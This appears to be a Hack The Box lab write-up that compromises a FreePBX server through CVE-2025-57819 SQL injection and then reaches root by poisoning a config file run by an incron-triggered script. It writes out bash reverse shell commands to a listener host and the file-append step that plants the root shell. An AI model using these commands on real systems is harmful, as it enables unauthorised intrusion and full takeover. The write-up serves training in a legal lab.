---
title: Connected - Hack The Box Walkthrough
date: 2026-12-12 00:00:00 +/-0530
categories: [HTB Machine Writeups, Easy]
tags: [cve-2025-57819,sqli,cronjobs,linux] 
media_subpath: /assets/img/connected/
image: img.jpg
---
Connected is a general machine you'd encounter in real life, it uses an old version of freepbx that leads to it's initial compromise, upon which we see misconfigured cron jobs to get a root shell. It is pretty straight forward. I haven't tried linpeas in this machine if you want you can do and let me know below.

Let's start.

## Enumeration
### nmap
We start with a nmap scan as always
```terminal
└─$ nmap 10.129.67.138   

Nmap scan report for 10.129.67.138
PORT    STATE SERVICE
22/tcp  open  ssh
80/tcp  open  http
443/tcp open  https

Nmap done: 1 IP address (1 host up) scanned in 9.31 seconds
```
So port 22, 80, 443 are open, we'll run a full scan for some additional info

```terminal
└─$ nmap 10.129.67.138 -p22,80,443 -A
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-09 21:59 +0530
Nmap scan report for 10.129.67.138
Host is up (0.096s latency).

PORT    STATE SERVICE  VERSION
22/tcp  open  ssh      OpenSSH 7.4 (protocol 2.0)
| ssh-hostkey: 
|   2048 4e:60:38:6f:e7:78:6c:ca:58:62:a1:f1:56:ae:8d:30 (RSA)
|   256 12:41:55:26:9d:ad:3d:e8:bf:4e:31:aa:d7:d1:a5:d2 (ECDSA)
|_  256 8e:b6:96:e0:21:83:5d:1d:ce:8d:e2:6a:dd:38:c6:75 (ED25519)
80/tcp  open  http     Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16)
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
|_http-title: Did not follow redirect to http://connected.htb/
443/tcp open  ssl/http Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16)
| ssl-cert: Subject: commonName=pbxconnect/organizationName=SomeOrganization/stateOrProvinceName=SomeState/countryName=--
| Not valid before: 2025-11-30T14:07:27
|_Not valid after:  2026-11-30T14:07:27
| http-robots.txt: 1 disallowed entry 
|_/
|_ssl-date: TLS randomness does not represent time
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
|_http-title: Did not follow redirect to /admin
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running (JUST GUESSING): Linux 4.X|5.X|2.6.X|3.X (97%), MikroTik RouterOS 7.X (97%)
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3 cpe:/o:linux:linux_kernel:2.6 cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:6
Aggressive OS guesses: Linux 4.15 - 5.19 (97%), Linux 5.0 - 5.14 (97%), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3) (97%), Linux 2.6.32 - 3.13 (91%), Linux 3.10 - 4.11 (91%), Linux 3.2 - 4.14 (91%), Linux 3.4 - 3.10 (91%), Linux 4.15 (91%), Linux 5.14 - 6.8 (91%), Linux 2.6.32 - 3.10 (91%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 2 hops
```
Now interestingly we can note the php version, it is vulnerable to php2shell but we won't be looking at that in this lab. You should note the info our scan gave as they come handy during exploits but in this lab it wont be needed so I'll proceed with the write-up.

### Host Setup
For accessing our web interfaces (port 80,443) we'll first need to configure our /etc/hosts file to include the ip and domain
```terminal
echo "<machine-ip> connected.htb" | sudo tee -a /etc/hosts
```
### Web Enumeration
As we visit connected.htb we are given a freepbx admin panel. Now if we pay a closer look on the freepbx version displayed at the bottom we'll note that it is 16.0.40.7.

![](freepbx-ver.png){: .shadow w="900"}

## Vulnerability Assessment
Now we see the freepbx version is below 16.0.89 which is vulnerable to unauthenticated SQLi leading to RCE (CVE-2025-57819). Now there are two ways I figured out to exploit this, one is through watchTowr and the other through Metasploit. I'll show both the process here but for the priv escalation process i'll be using the metasploit shell as it is easy to follow for most, but the process for both will be the same as we are spawning the same bash shell.

## Initial Foothold
### watchTowr
While I was searching for exploits I came across a post by a Sonny and Piotr explaining the full exploit, how it works and in the end the automation tool - watchTowr.

![](freepbx.png){: .shadow w="900"}

You can read the full documentation [here](https://labs.watchtowr.com/you-already-have-our-personal-data-take-our-phone-calls-too-freepbx-cve-2025-57819/) if you are interested and download watchTowr from [here](https://github.com/watchtowrlabs/watchTowr-vs-FreePBX-CVE-2025-57819?ref=labs.watchtowr.com). 
Then we use it to get RCE

![](watchtower.png){: .shadow w="900"}

Setup a listener using `nc -nlvp 4444` and send this bash command after url encoding it
```terminal
bash -i >& /dev/tcp/<local-ip>/4444 0>&1
```
And we'll have our first foothold

![](user-shell.png){: .shadow w="900"}

### Metasploit
The process is simple: you search for freepbx -> choose a module (3 in our case)

![](msf.png){: .shadow w="900"}

Fill the required options -> hit run and we get a meterpreter session

![](msf2.png){: .shadow w="900"}

And then we can simply get the user flag

![](user-flag.png){: .shadow w="900"}

## Privilege Escalation
Okayy now it's time to get root. Spawn a shell and look for the cron jobs (you can also get a reverse shell after spawning the shell if you want or prefer that interface)
```terminal
cat /etc/incron.d/*
```
![](shell.png){: .shadow w="900"}

Now let's see what are the writable files in the /etc directory

```terminal
find /etc -writable 2>/dev/null | grep -v "/etc/wanpipe\|/etc/asterisk\|/etc/schmooze" 
```
> _The directories (`/etc/wanpipe`, `/etc/asterisk`, and `/etc/schmooze`) are excluded as "false positives" because FreePBX intentionally grants the `asterisk` user write permissions to them so the web interface can generate and update configuration files means `asterisk` owns or has write access to hundreds of files in those three folders by design, leaving them in the `find` output floods our terminal and hides actual misconfigurations. We are looking for a **writable file outside those standard GUI folders** that gets executed or sourced by `root` during that restart sequence_

![](etc-w.png){: .shadow w="900"}

Okay dadhi has quite some writable files, and as it appears in both the outputs let's give it a try. The `/var/spool/asterisk/sysadmin/dahdi_restart IN_CLOSE_WRITE /usr/sbin/sysadmin_dahdi_restart` line seems interesting. What it says is if `/var/spool/asterisk/sysadmin/dahdi_restart` was written to then `/usr/sbin/sysadmin_dahdi_restart` will trigger. So we'll now take a loot at `/usr/sbin/sysadmin_dahdi_restart` and see what it holds

```terminal
cat /usr/sbin/sysadmin_dahdi_restart
```
![](dadhi1.png){: .shadow w="900"}

Okay so it triggers `/etc/init.d/dadhi`. Let's check that then

```terminal
cat /etc/init.d/dadhi
```
![](dadhi2.png){: .shadow w="900"}

Okay, so it uses the `/etc/dadhi/init.conf`. **BINGO!** we got our file. Now all we have to do is setup a listener `nc -nlvp 6666`, write out reverse shell to `/etc/dadhi/init.conf` and write something to `/var/spool/asterisk/sysadmin/dahdi_restart`. This will trigger the cronjob and hence trigger our payload that will give us a root shell on our listener.

```terminal
echo 'bash -c "bash -i >& /dev/tcp/<local-ip>/6666 0>&1" &' >> /etc/dahdi/init.conf
echo "restart" > /var/spool/asterisk/sysadmin/dahdi_restart
```
![](root-shell.png){: .shadow w="900"}

And now we can just cat out out flag

![](root-flag.png){: .shadow w="900"}

**And we successfully pwned the machine.**


